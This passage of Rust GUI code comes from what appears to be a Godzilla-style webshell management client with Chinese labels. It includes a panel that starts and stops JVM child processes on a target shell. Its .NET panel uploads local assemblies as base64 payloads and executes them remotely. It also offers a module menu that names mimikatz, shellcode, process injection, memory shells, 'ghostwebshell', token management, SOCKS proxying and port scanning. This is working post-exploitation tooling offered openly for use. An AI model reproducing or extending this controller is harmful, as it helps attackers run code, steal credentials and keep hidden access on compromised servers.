                if is_jar {
                    args["jarBase64"] = Value::String(b64);
                } else {
                    args["classBase64"] = Value::String(b64);
                }
            }
            st.error = None;
            st.cl_last_meta = Some(format!("classloader · {class_name}.{method}"));
            st.pending_op = "classloader.invoke".to_string();
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "classloader",
                build_module_params("invoke", args),
            ));
        }
    }
}

// ---------------------------------------------------------------------------
// JvmChildProcessTab: Godzilla-style JVM process manager (List / Start)
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum JvmTab {
    List,
    Start,
}

#[derive(Clone, Default)]
struct JvmProcRow {
    pid: String,
    name: String,
    main_class: String,
    state: String,
    is_current: bool,
    isolated_id: String,
}

struct JvmProcessState {
    tab: JvmTab,
    java_path: String,
    main_class: String,
    class_path: String,
    program_args: String,
    workdir: String,
    rows: Vec<JvmProcRow>,
    console: String,
    raw: String,
    show_raw: bool,
    pending: Option<PendingResult<Value>>,
    pending_op: String,
    refresh_after: bool,
    started_at: Option<Instant>,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
}

impl Default for JvmProcessState {
    fn default() -> Self {
        Self {
            tab: JvmTab::List,
            java_path: String::new(),
            main_class: String::new(),
            class_path: String::new(),
            program_args: String::new(),
            workdir: String::new(),
            rows: Vec::new(),
            console: String::new(),
            raw: String::new(),
            show_raw: false,
            pending: None,
            pending_op: String::new(),
            refresh_after: false,
            started_at: None,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
        }
    }
}

fn parse_jvm_process_rows(value: &Value) -> Vec<JvmProcRow> {
    let Some(arr) = value
        .get("processes")
        .or_else(|| value.get("list"))
        .and_then(Value::as_array)
    else {
        return Vec::new();
    };
    let mut rows: Vec<JvmProcRow> = Vec::new();
    for p in arr {
        let pid = p
            .get("pid")
            .or_else(|| p.get("processId"))
            .map(|v| match v {
                Value::String(s) => s.clone(),
                other => other.to_string(),
            })
            .unwrap_or_default();
        let row = JvmProcRow {
            pid: pid.clone(),
            name: p
                .get("name")
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_string(),
            main_class: p
                .get("mainClass")
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_string(),
            state: p
                .get("state")
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_string(),
            is_current: p.get("isCurrent").and_then(Value::as_bool).unwrap_or(false),
            isolated_id: p
                .get("isolatedProcessId")
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_string(),
        };
        if let Some(existing) = rows.iter_mut().find(|r| r.pid == pid && !pid.is_empty()) {
            if !row.isolated_id.is_empty() {
                existing.isolated_id = row.isolated_id;
            }
            if existing.main_class.is_empty() && !row.main_class.is_empty() {
                existing.main_class = row.main_class;
            }
            if existing.name.is_empty() && !row.name.is_empty() {
                existing.name = row.name;
            }
        } else {
            rows.push(row);
        }
    }
    rows
}

fn render_jvm_console_pane(
    ui: &mut Ui,
    palette: &Palette,
    state: &mut DesktopAppState,
    shell_id: &str,
    height: f32,
) {
    let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
        let st = state
            .workbench_store
            .get_or_default::<JvmProcessState>(shell_id);
        (
            st.pending.is_some(),
            st.last_task_id.clone(),
            st.last_elapsed_ms,
            st.last_meta.clone(),
            std::mem::take(&mut st.console),
            std::mem::take(&mut st.raw),
            st.show_raw,
            st.error.take(),
        )
    };
    render_console_pane(
        ui,
        palette,
        state,
        &format!("jvm_proc_out_{shell_id}"),
        loading,
        tid.as_deref(),
        elapsed,
        meta.as_deref(),
        height,
        &mut console,
        &mut raw,
        &mut show_raw,
        &mut err,
    );
    let st = state
        .workbench_store
        .get_or_default::<JvmProcessState>(shell_id);
    st.console = console;
    st.raw = raw;
    st.show_raw = show_raw;
    st.error = err;
}

pub fn render_jvm_process(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette_owned = state.palette();
    let palette = &palette_owned;
    let backend = state.backend.clone();
    let force_refresh = take_tab_refresh(state, shell_id, WorkbenchTab::JvmChildProcess);

    let mut do_list = force_refresh;
    let mut do_start = false;
    let mut stop_id: Option<String> = None;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    if force_refresh {
        let st = state
            .workbench_store
            .get_or_default::<JvmProcessState>(shell_id);
        st.tab = JvmTab::List;
    }

    {
        let st = state
            .workbench_store
            .get_or_default::<JvmProcessState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            let op = st.pending_op.clone();
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    if op == "list" {
                        st.rows = parse_jvm_process_rows(&v);
                    }
                    st.console = format_console_result("jvm_process", &v);
                    st.raw = pretty_json(&v);
                    st.show_raw = false;
                    if op == "stop" {
                        st.refresh_after = true;
                    }
                }
                Err(e) => {
                    let msg = format!("jvm_process 调用失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
        if st.refresh_after && st.pending.is_none() {
            st.refresh_after = false;
            do_list = true;
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, tab_now) = {
        let st = state
            .workbench_store
            .get_or_default::<JvmProcessState>(shell_id);
        (st.pending.is_some(), st.tab)
    };
    if !loading_now && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter)) {
        match tab_now {
            JvmTab::List => do_list = true,
            JvmTab::Start => do_start = true,
        }
    }

    workbench_toolbar(ui, palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<JvmProcessState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            if underline_tab(ui, palette, "进程列表", st.tab == JvmTab::List).clicked() {
                st.tab = JvmTab::List;
            }
            if underline_tab(ui, palette, "启动子 JVM", st.tab == JvmTab::Start).clicked() {
                st.tab = JvmTab::Start;
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                if loading {
                    if secondary_button(ui, palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                } else {
                    match st.tab {
                        JvmTab::List => {
                            if primary_button(ui, palette, "刷新列表").clicked() {
                                do_list = true;
                            }
                        }
                        JvmTab::Start => {
                            if primary_button(ui, palette, "启动子 JVM (Ctrl+Enter)").clicked() {
                                do_start = true;
                            }
                        }
                    }
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<JvmProcessState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 JVM 子进程请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let tab = state
        .workbench_store
        .get_or_default::<JvmProcessState>(shell_id)
        .tab;
    match tab {
        JvmTab::List => {
            Frame::NONE
                .inner_margin(Margin::symmetric(10, 8))
                .show(ui, |ui| {
                    let avail_h = ui.available_height().max(240.0);
                    let (show_raw, has_raw, loading, rows) = {
                        let st = state
                            .workbench_store
                            .get_or_default::<JvmProcessState>(shell_id);
                        (
                            st.show_raw,
                            !st.raw.is_empty(),
                            st.pending.is_some(),
                            st.rows.clone(),
                        )
                    };
                    if show_raw && has_raw {
                        render_jvm_console_pane(ui, palette, state, shell_id, avail_h);
                        return;
                    }
                    let mut toggle_raw = false;
                    let mut refresh_clicked = false;
                    ui.horizontal(|ui| {
                        ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                        ui.label(
                            RichText::new("JVM 进程列表")
                                .font(semibold_font_for(ui, metrics::FONT_SM))
                                .color(palette.text_primary),
                        );
                        status_badge(
                            ui,
                            palette,
                            &format!("{} 个进程", rows.len()),
                            BadgeTone::Info,
                        );
                        ui.label(
                            RichText::new(
                                "当前 JVM、jps 进程与本会话启动的子进程；子进程可直接停止",
                            )
                            .size(metrics::FONT_XS)
                            .color(palette.text_muted),
                        );
                        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                            if has_raw && ghost_button(ui, palette, "原始 JSON", false).clicked()
                            {
                                toggle_raw = true;
                            }
                            if secondary_button(ui, palette, "刷新").clicked() {
                                refresh_clicked = true;
                            }
                        });
                    });
                    if let Some(err) = state
                        .workbench_store
                        .get_or_default::<JvmProcessState>(shell_id)
                        .error
                        .clone()
                    {
                        if error_banner(ui, palette, &err) {
                            let st = state
                                .workbench_store
                                .get_or_default::<JvmProcessState>(shell_id);
                            st.error = None;
                        }
                        ui.add_space(4.0);
                    }
                    if toggle_raw {
                        let st = state
                            .workbench_store
                            .get_or_default::<JvmProcessState>(shell_id);
                        st.show_raw = true;
                    }
                    if refresh_clicked {
                        do_list = true;
                    }
                    let content_h = (avail_h - 64.0).max(140.0);
                    if rows.is_empty() {
                        Frame::NONE
                            .fill(palette.bg_surface)
                            .stroke(Stroke::new(metrics::STROKE_UI, palette.border))
                            .inner_margin(Margin::symmetric(10, 8))
                            .show(ui, |ui| {
                                let w = ui.available_width().max(120.0);
                                ui.set_min_size(Vec2::new(w - 20.0, content_h));
                                ui.allocate_ui_with_layout(
                                    Vec2::new((w - 20.0).max(100.0), content_h - 16.0),
                                    Layout::top_down(Align::Center),
                                    |ui| {
                                        ui.add_space((content_h * 0.3).max(8.0));
                                        if loading {
                                            ui.spinner();
                                            ui.add_space(6.0);
                                            ui.label(
                                                RichText::new("正在获取 JVM 进程列表...")
                                                    .size(metrics::FONT_SM)
                                                    .color(palette.text_muted),
                                            );
                                        } else {
                                            paint_icon(
                                                ui,
                                                IconKind::Process,
                                                22.0,
                                                palette.text_muted,
                                            );
                                            ui.add_space(6.0);
                                            ui.label(
                                                RichText::new("暂无进程数据，点击「刷新列表」获取")
                                                    .size(metrics::FONT_SM)
                                                    .color(palette.text_primary),
                                            );
                                        }
                                    },
                                );
                            });
                    } else {
                        egui::ScrollArea::both()
                            .id_salt(("jvm_proc_table_scroll", shell_id))
                            .max_height(content_h)
                            .auto_shrink([false, false])
                            .show(ui, |ui| {
                                egui::Grid::new(("jvm_proc_grid", shell_id))
                                    .num_columns(5)
                                    .striped(true)
                                    .spacing([14.0, 6.0])
                                    .min_col_width(64.0)
                                    .show(ui, |ui| {
                                        for h in ["PID", "名称 / 主类", "状态", "类型", "操作"]
                                        {
                                            ui.label(
                                                RichText::new(h)
                                                    .font(semibold_font_for(ui, metrics::FONT_SM))
                                                    .color(palette.text_muted),
                                            );
                                        }
                                        ui.end_row();
                                        for row in &rows {
                                            ui.label(
                                                RichText::new(&row.pid)
                                                    .monospace()
                                                    .size(metrics::FONT_SM)
                                                    .color(palette.text_primary),
                                            );
                                            let display_name = if row.name.is_empty() {
                                                row.main_class.as_str()
                                            } else {
                                                row.name.as_str()
                                            };
                                            ui.label(
                                                RichText::new(display_name)
                                                    .monospace()
                                                    .size(metrics::FONT_SM)
                                                    .color(palette.text_primary),
                                            )
                                            .on_hover_text(format!(
                                                "{}\n主类: {}",
                                                display_name, row.main_class
                                            ));
                                            let state_label = if row.state.is_empty() {
                                                "unknown"
                                            } else {
                                                row.state.as_str()
                                            };
                                            let state_tone = if row.state == "running" {
                                                BadgeTone::Success
                                            } else {
                                                BadgeTone::Neutral
                                            };
                                            status_badge(ui, palette, state_label, state_tone);
                                            if row.is_current {
                                                status_badge(
                                                    ui,
                                                    palette,
                                                    "当前 JVM",
                                                    BadgeTone::Info,
                                                );
                                            } else if !row.isolated_id.is_empty() {
                                                status_badge(
                                                    ui,
                                                    palette,
                                                    &format!("子进程 {}", row.isolated_id),
                                                    BadgeTone::Info,
                                                );
                                            } else {
                                                status_badge(
                                                    ui,
                                                    palette,
                                                    "jps 进程",
                                                    BadgeTone::Neutral,
                                                );
                                            }
                                            if !row.isolated_id.is_empty() {
                                                if ui
                                                    .add_enabled_ui(!loading, |ui| {
                                                        secondary_button(ui, palette, "停止")
                                                    })
                                                    .inner
                                                    .clicked()
                                                {
                                                    stop_id = Some(row.isolated_id.clone());
                                                }
                                            } else {
                                                ui.label(
                                                    RichText::new("—")
                                                        .size(metrics::FONT_SM)
                                                        .color(palette.text_disabled),
                                                );
                                            }
                                            ui.end_row();
                                        }
                                    });
                            });
                    }
                });
        }
        JvmTab::Start => {
            {
                let st = state
                    .workbench_store
                    .get_or_default::<JvmProcessState>(shell_id);
                plugin_form_strip(ui, palette, |ui| {
                    ui.horizontal_wrapped(|ui| {
                        form_label(ui, palette, "Java 可执行文件:");
                        form_input(ui, &mut st.java_path, 300.0, "留空自动使用目标 JVM 的 java");
                        form_label(ui, palette, "主类:");
                        form_input(ui, &mut st.main_class, 220.0, "必填，如 com.example.Main");
                    });
                    ui.horizontal_wrapped(|ui| {
                        form_label(ui, palette, "ClassPath:");
                        form_input(
                            ui,
                            &mut st.class_path,
                            250.0,
                            "可选，如 /tmp/app.jar 或目录",
                        );
                        form_label(ui, palette, "程序参数:");
                        form_input(ui, &mut st.program_args, 180.0, "空格分隔");
                        form_label(ui, palette, "工作目录:");
                        form_input(ui, &mut st.workdir, 160.0, "可选");
                    });
                    ui.label(
                        RichText::new(
                            "说明: 在目标上启动一个独立 JVM 子进程（使用目标 JDK/JRE 的 java 运行指定主类）；启动后可在“进程列表”查看 PID 并停止。",
                        )
                        .size(metrics::FONT_XS)
                        .color(palette.text_muted),
                    );
                });
            }
            Frame::NONE
                .inner_margin(Margin::symmetric(10, 8))
                .show(ui, |ui| {
                    let console_h = ui.available_height().max(240.0);
                    render_jvm_console_pane(ui, palette, state, shell_id, console_h);
                });
        }
    }

    if let Some(id) = stop_id {
        let st = state
            .workbench_store
            .get_or_default::<JvmProcessState>(shell_id);
        if st.pending.is_none() {
            st.error = None;
            st.last_meta = Some(format!("jvm_process.stop · {id}"));
            st.pending_op = "stop".to_string();
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "jvm_process",
                build_module_params("stop", json!({ "isolatedProcessId": id })),
            ));
        }
        return;
    }

    if do_start {
        let st = state
            .workbench_store
            .get_or_default::<JvmProcessState>(shell_id);
        if st.pending.is_none() {
            let main_class = st.main_class.trim().to_string();
            if main_class.is_empty() {
                st.error = Some("请填写主类（mainClass）".to_string());
            } else {
                let mut args = json!({ "mainClass": main_class });
                if !st.java_path.trim().is_empty() {
                    args["javaPath"] = Value::String(st.java_path.trim().to_string());
                }
                if !st.class_path.trim().is_empty() {
                    args["classPath"] = Value::String(st.class_path.trim().to_string());
                }
                if !st.program_args.trim().is_empty() {
                    args["args"] = Value::String(st.program_args.trim().to_string());
                }
                if !st.workdir.trim().is_empty() {
                    args["workdir"] = Value::String(st.workdir.trim().to_string());
                }
                st.error = None;
                st.last_meta = Some("jvm_process.start".to_string());
                st.pending_op = "start".to_string();
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "jvm_process",
                    build_module_params("start", args),
                ));
            }
        }
    } else if do_list {
        let st = state
            .workbench_store
            .get_or_default::<JvmProcessState>(shell_id);
        if st.pending.is_none() {
            st.error = None;
            st.last_meta = Some("jvm_process.list".to_string());
            st.pending_op = "list".to_string();
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "jvm_process",
                build_module_params("list", json!({})),
            ));
        }
    }
}

// ---------------------------------------------------------------------------
// CSharpToolsTab
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum CSharpSubMode {
    Assembly,
    Module,
}

struct CSharpToolsState {
    sub_mode: CSharpSubMode,
    local_file_path: String,
    local_file_size: Option<u64>,
    module_name: String,
    method: String,
    command_args: String,
    extra_args_json: String,
    output: String,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending_plugin: Option<PendingResult<PluginExecuteResponse>>,
    pending_module: Option<PendingResult<Value>>,
}

impl Default for CSharpToolsState {
    fn default() -> Self {
        Self {
            sub_mode: CSharpSubMode::Assembly,
            local_file_path: String::new(),
            local_file_size: None,
            module_name: "info".to_string(),
            method: "basic".to_string(),
            command_args: String::new(),
            extra_args_json: "{}".to_string(),
            output: String::new(),
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending_plugin: None,
            pending_module: None,
        }
    }
}

pub fn render_csharp(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let refresh_req = take_tab_refresh(state, shell_id, WorkbenchTab::CSharpTools);

    let mut run_plugin: Option<(&'static str, Value, String)> = if refresh_req {
        Some(("dotnet.info", json!({}), "dotnet.info".to_string()))
    } else {
        None
    };
    let mut run_module: Option<(String, Value, String)> = None;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<CSharpToolsState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending_plugin) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(resp) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&resp.result);
                    st.output = pretty_json(&resp.result);
                }
                Err(e) => {
                    let msg = format!(".NET 插件执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
        if let Some(res) = PendingResult::poll_slot(&mut st.pending_module) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(val) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&val);
                    st.output = pretty_json(&val);
                }
                Err(e) => {
                    let msg = format!(".NET 模块执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let loading_now = {
        let st = state
            .workbench_store
            .get_or_default::<CSharpToolsState>(shell_id);
        st.pending_plugin.is_some() || st.pending_module.is_some()
    };
    let ctrl_enter =
        !loading_now && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter));

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<CSharpToolsState>(shell_id);
        let loading = st.pending_plugin.is_some() || st.pending_module.is_some();
        ui.horizontal(|ui| {
            if underline_tab(
                ui,
                &palette,
                "程序集执行",
                st.sub_mode == CSharpSubMode::Assembly,
            )
            .clicked()
            {
                st.sub_mode = CSharpSubMode::Assembly;
            }
            if underline_tab(
                ui,
                &palette,
                "模块调用",
                st.sub_mode == CSharpSubMode::Module,
            )
            .clicked()
            {
                st.sub_mode = CSharpSubMode::Module;
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                if ui
                    .add_enabled_ui(!loading, |ui| {
                        primary_button(ui, &palette, "探测 .NET 信息")
                    })
                    .inner
                    .clicked()
                {
                    run_plugin = Some(("dotnet.info", json!({}), "dotnet.info".into()));
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<CSharpToolsState>(shell_id);
        st.pending_plugin = None;
        st.pending_module = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 .NET 请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let split_spec = SplitPaneSpec::new(
        Id::new(("csharp_tools_split", shell_id)),
        0.34,
        240.0,
        260.0,
    );
    split_two_panes_resizable(
        ui,
        &palette,
        split_spec,
        state,
        |ui, state, avail_h| {
            render_left_config_pane(ui, &palette, ("cs_cfg_scroll", shell_id), avail_h, |ui| {
                let st = state
                    .workbench_store
                    .get_or_default::<CSharpToolsState>(shell_id);
                let loading = st.pending_plugin.is_some() || st.pending_module.is_some();

                match st.sub_mode {
                    CSharpSubMode::Assembly => {
                        ui.horizontal(|ui| {
                            if secondary_button(ui, &palette, "选择本地 .exe/.dll").clicked() {
                                if let Some(p) = rfd::FileDialog::new()
                                    .add_filter("PE Assembly", &["exe", "dll", "bin"])
                                    .pick_file()
                                {
                                    st.local_file_size =
                                        std::fs::metadata(&p).ok().map(|m| m.len());
                                    st.local_file_path = p.display().to_string();
                                }
                            }
                        });

                        render_compact_file_chip(
                            ui,
                            &palette,
                            &mut st.local_file_path,
                            &mut st.local_file_size,
                        );

                        let input_w = (ui.available_width() - 56.0).clamp(110.0, 320.0);
                        ui.horizontal(|ui| {
                            ui.label(
                                RichText::new("参数:")
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                            ui.add(
                                egui::TextEdit::singleline(&mut st.command_args)
                                    .font(egui::TextStyle::Monospace)
                                    .desired_width(input_w)
                                    .vertical_align(Align::Center)
                                    .hint_text("例如: -cmd \"whoami\""),
                            );
                        });

                        let exec_clicked = ui
                            .add_enabled_ui(!loading, |ui| {
                                primary_button(ui, &palette, "执行载荷")
                                    .on_hover_text("执行程序集载荷 (Ctrl+Enter)")
                            })
                            .inner
                            .clicked();
                        if exec_clicked || ctrl_enter {
                            let target_path = if !st.local_file_path.is_empty() {
                                Some(PathBuf::from(&st.local_file_path))
                            } else {
                                None
                            };
                            if let Some(path) = target_path {
                                match std::fs::read(&path) {
                                    Ok(bytes) => {
                                        st.local_file_size = Some(bytes.len() as u64);
                                        let b64 = base64::engine::general_purpose::STANDARD
                                            .encode(&bytes);
                                        let fname = path
                                            .file_name()
                                            .and_then(|n| n.to_str())
                                            .unwrap_or("assembly.dll");
                                        let meta = format!("peexec · {fname}");
                                        run_plugin = Some((
                                            "dotnet.module",
                                            json!({
                                                "module": "peexec",
                                                "method": "execute",
                                                "args": {
                                                    "name": fname,
                                                    "assemblyBytes": b64,
                                                    "args": st.command_args.trim(),
                                                }
                                            }),
                                            meta,
                                        ));
                                    }
                                    Err(e) => st.error = Some(format!("读取程序集失败: {e}")),
                                }
                            } else {
                                st.error = Some("请先选择本地程序集文件 (.exe/.dll)".to_string());
                            }
                        }
                    }
                    CSharpSubMode::Module => {
                        let input_w = (ui.available_width() - 88.0).clamp(110.0, 320.0);
                        egui::Grid::new(("cs_mod_grid", shell_id))
                            .num_columns(2)
                            .striped(false)
                            .min_col_width(72.0)
                            .spacing([8.0, 6.0])
                            .show(ui, |ui| {
                                ui.label(
                                    RichText::new("模块名称:")
                                        .size(metrics::FONT_SM)
                                        .color(palette.text_muted),
                                );
                                egui::ComboBox::from_id_salt(("cs_mod", shell_id))
                                    .selected_text(&st.module_name)
                                    .width(input_w)
                                    .show_ui(ui, |ui| {
                                        for m in [
                                            "info",
                                            "cmdexec",
                                            "filemanager",
                                            "taskmanager",
                                            "interactive_shell",
                                            "tcp_proxy",
                                            "socks5",
                                            "http_proxy",
                                            "zip",
                                            "database",
                                            "portscan",
                                            "avscan",
                                            "peexec",
                                            "reflective_dll",
                                            "screen",
                                            "tokenmanager",
                                            "shellcode",
                                            "bof",
                                            "memoryspider",
                                            "evalcode",
                                            "memshell",
                                            "ghostwebshell",
                                            "mimikatz",
                                            "policyprobe",
                                            "machinekey",
                                            "enumdatabaseconn",
                                            "kingdee",
                                            "sharpweb",
                                            "process_inject",
                                            "presets",
                                        ] {
                                            ui.selectable_value(
                                                &mut st.module_name,
                                                m.to_string(),
                                                m,
                                            );
                                        }
                                    });
                                ui.end_row();

                                ui.label(
                                    RichText::new("调用方法:")
                                        .size(metrics::FONT_SM)
                                        .color(palette.text_muted),
                                );
                                ui.add(
                                    egui::TextEdit::singleline(&mut st.method)
                                        .font(egui::TextStyle::Monospace)
                                        .desired_width(input_w)
                                        .vertical_align(Align::Center),
                                );
                                ui.end_row();
                            });

                        ui.horizontal(|ui| {
                            ui.label(
                                RichText::new("参数 JSON:")
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                                if ghost_button(ui, &palette, "JSON 格式化", false).clicked() {
                                    format_json_in_place(&mut st.extra_args_json, &mut st.error);
                                }
                            });
                        });

                        let editor_h = (avail_h - 190.0).clamp(120.0, 320.0);
                        let json_id = format!("cs_args_{shell_id}");
                        numbered_workbench_code_area_with_lang(
                            ui,
                            &palette,
                            &json_id,
                            &mut st.extra_args_json,
                            CodeLang::Json,
                            true,
                            editor_h,
                        );

                        let mut trigger_plugin = ctrl_enter;
                        let mut trigger_direct = false;
                        ui.horizontal(|ui| {
                            if ui
                                .add_enabled_ui(!loading, |ui| {
                                    primary_button(ui, &palette, "调用 dotnet.module")
                                        .on_hover_text("调用 dotnet.module (Ctrl+Enter)")
                                })
                                .inner
                                .clicked()
                            {
                                trigger_plugin = true;
                            }
                            if ui
                                .add_enabled_ui(!loading, |ui| {
                                    secondary_button(ui, &palette, "直接调用")
                                })
                                .inner
                                .clicked()
                            {
                                trigger_direct = true;
                            }
                        });
                        if trigger_plugin {
                            match parse_json_object(&st.extra_args_json) {
                                Ok(args_val) => {
                                    st.error = None;
                                    let mod_name = st.module_name.trim().to_string();
                                    let method = st.method.trim().to_string();
                                    let meta = format!("dotnet.module · {mod_name}.{method}");
                                    run_plugin = Some((
                                        "dotnet.module",
                                        json!({
                                            "module": mod_name,
                                            "method": method,
                                            "args": args_val,
                                        }),
                                        meta,
                                    ));
                                }
                                Err(e) => st.error = Some(e),
                            }
                        } else if trigger_direct {
                            match parse_json_object(&st.extra_args_json) {
                                Ok(args_val) => {
                                    st.error = None;
                                    let mod_name = st.module_name.trim().to_string();
                                    let method = st.method.trim().to_string();
                                    let meta = format!("{mod_name}.{method}");
                                    run_module = Some((
                                        mod_name,
                                        build_module_params(&method, args_val),
                                        meta,
                                    ));
                                }
                                Err(e) => st.error = Some(e),
                            }
                        }
                    }
                }
            });
        },
        |ui, state, avail_h| {
            let (mut out, mut err, loading, tid, elapsed_ms, meta) = {
                let st = state
                    .workbench_store
                    .get_or_default::<CSharpToolsState>(shell_id);
                (
                    std::mem::take(&mut st.output),
                    st.error.take(),
                    st.pending_plugin.is_some() || st.pending_module.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                )
            };
            let id_salt = format!("cs_out_{shell_id}");
            render_right_output_pane(
                ui,
                &palette,
                state,
                &id_salt,
                ".NET 执行结果",
                loading,
                tid.as_deref(),
                elapsed_ms,
                meta.as_deref(),
                avail_h,
                &mut out,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<CSharpToolsState>(shell_id);
            st.output = out;
            st.error = err;
        },
    );

    if let Some((pid, params, meta)) = run_plugin {
        let st = state
            .workbench_store
            .get_or_default::<CSharpToolsState>(shell_id);
        st.last_meta = Some(meta);
        st.started_at = Some(Instant::now());
        st.pending_plugin = Some(backend.execute_plugin(shell_id, pid, params));
    } else if let Some((module, params, meta)) = run_module {
        let st = state
            .workbench_store
            .get_or_default::<CSharpToolsState>(shell_id);
        st.last_meta = Some(meta);
        st.started_at = Some(Instant::now());
        st.pending_module = Some(backend.invoke_module(shell_id, module, params));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn java_tool_modules_align_with_runtime_and_plugin() {
        for module in ["screen", "avscan", "classloader"] {
            assert!(
                ws_plugin::builtin::java::JAVA_MODULES.contains(&module),
                "dedicated Java tool '{module}' missing from ws-plugin JAVA_MODULES"
            );
            assert!(
                ws_runtime::runtime_module(module).is_some(),
                "dedicated Java tool '{module}' missing from ws-runtime"
            );
        }
    }

    #[test]
    fn class_name_parser_and_screenshot_decode_work() {
        use base64::Engine as _;
        let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("../../assets/runtime/java/classes/zq7kx/modules/ClassLoaderModule.class");
        let bytes = std::fs::read(path).expect("read bundled class");
        assert_eq!(
            class_name_from_class_bytes(&bytes).as_deref(),
            Some("zq7kx.modules.ClassLoaderModule")
        );
        assert!(class_name_from_class_bytes(b"not a class").is_none());

        let img = image::RgbaImage::from_pixel(2, 3, image::Rgba([10, 20, 30, 255]));
        let mut buf = std::io::Cursor::new(Vec::new());
        image::DynamicImage::ImageRgba8(img)
            .write_to(&mut buf, image::ImageFormat::Png)
            .expect("encode png");
        let b64 = base64::engine::general_purpose::STANDARD.encode(buf.get_ref());
        let shot = ScreenShot::from_png_b64(&b64).expect("decode screenshot");
        assert_eq!((shot.width, shot.height), (2, 3));
        assert_eq!(shot.rgba.len(), 2 * 3 * 4);
        assert!(ScreenShot::from_png_b64("not-base64!").is_none());
    }
}
